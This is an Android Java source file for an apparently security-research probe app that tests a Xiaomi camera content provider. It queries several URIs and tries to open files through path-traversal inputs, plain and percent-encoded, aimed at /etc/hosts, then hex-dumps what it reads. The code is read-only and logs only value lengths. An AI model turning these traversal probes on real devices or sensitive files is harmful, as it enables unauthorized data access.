package com.chai.stprobe;

import android.app.Activity;
import android.content.ContentResolver;
import android.database.Cursor;
import android.net.Uri;
import android.os.Bundle;
import android.os.ParcelFileDescriptor;
import android.os.Process;
import android.util.Log;
import android.widget.ScrollView;
import android.widget.TextView;

import java.io.File;
import java.io.FileInputStream;
import java.io.FileOutputStream;
import java.io.OutputStreamWriter;
import java.nio.charset.StandardCharsets;

/**
 * Read-only content provider probe.
 *
 * Runs as an unprivileged app: no uses-permission is declared in the manifest.
 * Output goes to the app's own external files dir, never to an absolute /sdcard path.
 */
public class MainActivity extends Activity {

    private static final String TAG = "STPROBE";
    private static final String AUTH =
            "com.xiaomi.camera.parallelservice.provider.SpecialTypesProvider";

    private final StringBuilder sb = new StringBuilder();
    private TextView view;

    /** Paths queried as-is. */
    private static final String[] QUERY_PATHS = {
            "processing",
            "processing/0",
            "processing/1",
            "processing/12345",
    };

    /** Paths handed to openFileDescriptor, including traversal shapes. */
    private static final String[] OPEN_PATHS = {
            "processing/0",
            "processing/1",
            "processing/12345",
            "processing/../0",
            "processing/../../../../etc/hosts",
            "processing/%2e%2e/%2e%2e/%2e%2e/%2e%2e/etc/hosts",
            "processing/0/../../../../etc/hosts",
            "processing/0%2f..%2f..%2f..%2f..%2fetc%2fhosts",
    };

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);

        view = new TextView(this);
        view.setTextSize(12f);
        ScrollView scroller = new ScrollView(this);
        scroller.addView(view);
        setContentView(scroller);

        line("STPROBE_START uid=" + Process.myUid() + " pkg=" + getPackageName());
        line("AUTH=" + AUTH);
        line("OUT=" + outFile().getAbsolutePath());

        ContentResolver cr = getContentResolver();

        for (String p : QUERY_PATHS) {
            tryQuery(cr, uriFor(p));
        }
        for (String p : OPEN_PATHS) {
            tryOpen(cr, uriFor(p));
        }

        line("STPROBE_DONE");
        flush();
        view.setText(sb.toString());
    }

    private static String uriFor(String path) {
        return "content://" + AUTH + "/" + path;
    }

    private File outFile() {
        File dir = getExternalFilesDir(null);
        if (dir == null) {
            dir = getFilesDir();
        }
        if (dir != null && !dir.exists()) {
            dir.mkdirs();
        }
        return new File(dir, "stprobe.txt");
    }

    private void line(String s) {
        Log.i(TAG, s);
        sb.append(s).append('\n');
    }

    private void flush() {
        OutputStreamWriter w = null;
        try {
            FileOutputStream fos = new FileOutputStream(outFile(), false);
            w = new OutputStreamWriter(fos, StandardCharsets.UTF_8);
            w.write(sb.toString());
            w.flush();
        } catch (Throwable t) {
            Log.e(TAG, "flush failed", t);
        } finally {
            if (w != null) {
                try { w.close(); } catch (Throwable ignored) { }
            }
        }
    }

    private void tryQuery(ContentResolver cr, String uriString) {
        line("=== QUERY " + uriString);
        Cursor c = null;
        try {
            Uri uri = Uri.parse(uriString);
            c = cr.query(uri, null, null, null, null);
            if (c == null) {
                line("cursor=null");
            } else {
                line("cursor=OK rows=" + c.getCount() + " cols=" + c.getColumnCount());
                if (c.getCount() > 0 && c.moveToFirst()) {
                    String[] names = c.getColumnNames();
                    StringBuilder row = new StringBuilder("row0: ");
                    for (int i = 0; i < names.length; i++) {
                        String v;
                        try {
                            v = c.getString(i);
                        } catch (Throwable t) {
                            v = "<" + t.getClass().getSimpleName() + ">";
                        }
                        // Column name and value length only -- never raw account data.
                        row.append(names[i]).append('=')
                           .append(v == null ? "null" : "[" + v.length() + " chars]")
                           .append(' ');
                    }
                    line(row.toString());
                }
            }
        } catch (Throwable t) {
            line("EX " + t.getClass().getName() + ": " + t.getMessage());
            Throwable cause = t.getCause();
            if (cause != null) {
                line("cause " + cause.getClass().getName() + ": " + cause.getMessage());
            }
        } finally {
            if (c != null) {
                try { c.close(); } catch (Throwable ignored) { }
            }
        }
    }

    private void tryOpen(ContentResolver cr, String uriString) {
        line("=== OPEN " + uriString);
        ParcelFileDescriptor pfd = null;
        try {
            Uri uri = Uri.parse(uriString);
            pfd = cr.openFileDescriptor(uri, "r");
            if (pfd == null) {
                line("pfd=null");
                return;
            }
            line("pfd=OK fd=" + pfd.getFd() + " statSize=" + pfd.getStatSize());

            FileInputStream in = null;
            try {
                in = new FileInputStream(pfd.getFileDescriptor());
                byte[] buf = new byte[64];
                int n = in.read(buf);
                StringBuilder hex = new StringBuilder();
                for (int i = 0; i < n; i++) {
                    hex.append(String.format("%02x", buf[i]));
                }
                line("read_n=" + n + " hex=" + hex);
            } finally {
                if (in != null) {
                    try { in.close(); } catch (Throwable ignored) { }
                }
            }
        } catch (Throwable t) {
            line("EX " + t.getClass().getName() + ": " + t.getMessage());
            Throwable cause = t.getCause();
            if (cause != null) {
                line("cause " + cause.getClass().getName() + ": " + cause.getMessage());
            }
        } finally {
            if (pfd != null) {
                try { pfd.close(); } catch (Throwable ignored) { }
            }
        }
    }
}
